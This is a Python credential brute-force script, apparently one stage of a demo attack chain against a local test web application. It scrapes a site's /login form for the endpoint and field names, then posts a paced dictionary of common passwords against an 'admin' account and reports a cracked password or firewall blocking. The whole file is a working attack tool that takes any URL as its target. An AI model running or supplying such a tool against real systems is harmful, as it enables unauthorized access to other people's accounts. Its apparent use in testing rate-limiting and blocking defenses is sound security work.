#!/usr/bin/env python3
"""
Attack Stage 2: Black-Box Credential Brute Force (MITRE T1110)
===============================================================
Discovers the target authentication endpoint by inspecting /login HTML forms,
then conducts a paced dictionary attack showing live TEMP_HOLD / SOFT_HOLD (429) and BLOCK (403) enforcement.
"""

import argparse
from html.parser import HTMLParser
import time
from urllib.parse import urljoin

import httpx

PASSWORD_DICTIONARY = [
    "123456",
    "password",
    "admin",
    "admin123",
    "letmein",
    "qwerty",
    "welcome2026",
    "hunter2",
    "Welcome!2026",
    "root1234",
    "Passw0rd!",
    "changeme",
    "dragon99",
    "sunshine!",
    "trustno1",
    "shadow2026",
    "apexmart123",
    "superadmin",
    "masterkey!",
    "football1",
    "iloveyou!",
    "monkey123",
    "access2026",
    "security99",
    "p@ssword123",
]


class LoginFormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.action = "/api/auth/login"
        self.fields: list[str] = []
        self._in_form = False

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        attr_map = dict(attrs)
        if tag == "form":
            self._in_form = True
            if attr_map.get("action"):
                self.action = attr_map["action"] or "/api/auth/login"
        elif tag == "input" and self._in_form and attr_map.get("name"):
            self.fields.append(attr_map["name"])

    def handle_endtag(self, tag: str) -> None:
        if tag == "form":
            self._in_form = False


def discover_login_endpoint(client: httpx.Client, target: str) -> tuple[str, str, str]:
    try:
        resp = client.get(f"{target}/login")
        if resp.status_code == 200:
            parser = LoginFormParser()
            parser.feed(resp.text)
            user_field = next((f for f in parser.fields if "user" in f.lower() or "email" in f.lower()), "username")
            pass_field = next((f for f in parser.fields if "pass" in f.lower()), "password")
            return urljoin(target + "/", parser.action), user_field, pass_field
    except httpx.RequestError:
        pass
    return f"{target}/api/auth/login", "username", "password"


def run_brute_force(target: str, username: str = "admin", delay: float = 1.1) -> str | None:
    target = target.rstrip("/")
    print("\n" + "=" * 65)
    print(" ATTACK STAGE 2 // CREDENTIAL BRUTE FORCE")
    with httpx.Client(timeout=18.0, follow_redirects=False) as client:
        login_url, user_field, pass_field = discover_login_endpoint(client, target)
        print(f" Discovered Form Endpoint: {login_url} (fields: {user_field}, {pass_field})")
        print(f" Target Account:           {username} ({len(PASSWORD_DICTIONARY)} candidates, {delay:.2f}s delay)")
        print("=" * 65 + "\n")

        blocked_streak = 0
        for idx, password in enumerate(PASSWORD_DICTIONARY, start=1):
            try:
                resp = client.post(
                    login_url,
                    json={user_field: username, pass_field: password},
                    headers={"Accept": "application/json"},
                )
                if resp.status_code == 200:
                    print(f"  [+] Attempt {idx:02d}: CRACKED! {username}:{password}")
                    return password
                elif resp.status_code == 429:
                    msg = resp.json().get("message", "Security hold") if "json" in resp.headers.get("content-type", "") else "Held"
                    print(f"  [!] Attempt {idx:02d}: HELD ({password}) -> HTTP 429 ({msg})")
                elif resp.status_code == 403:
                    blocked_streak += 1
                    print(f"  [-] Attempt {idx:02d}: BLOCKED ({password}) -> HTTP 403 (Active Firewall Containment)")
                    if blocked_streak >= 3:
                        print("\n [!] Firewall containment blocked brute force attempts.")
                        return None
                else:
                    print(f"  [-] Attempt {idx:02d}: failed ({password}) -> HTTP {resp.status_code}")
            except httpx.RequestError as exc:
                print(f"  [!] Attempt {idx:02d}: connection error -> {exc}")
            time.sleep(delay)

    print("\n [!] Dictionary exhausted without cracking credentials.")
    return None


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Black-box HTTP form brute force tool")
    parser.add_argument("--target", default="http://127.0.0.1:5000", help="Target HTTP URL")
    parser.add_argument("--username", default="admin", help="Target account username")
    parser.add_argument("--delay", type=float, default=1.1, help="Delay between password guesses (seconds)")
    args = parser.parse_args()
    run_brute_force(args.target, username=args.username, delay=args.delay)
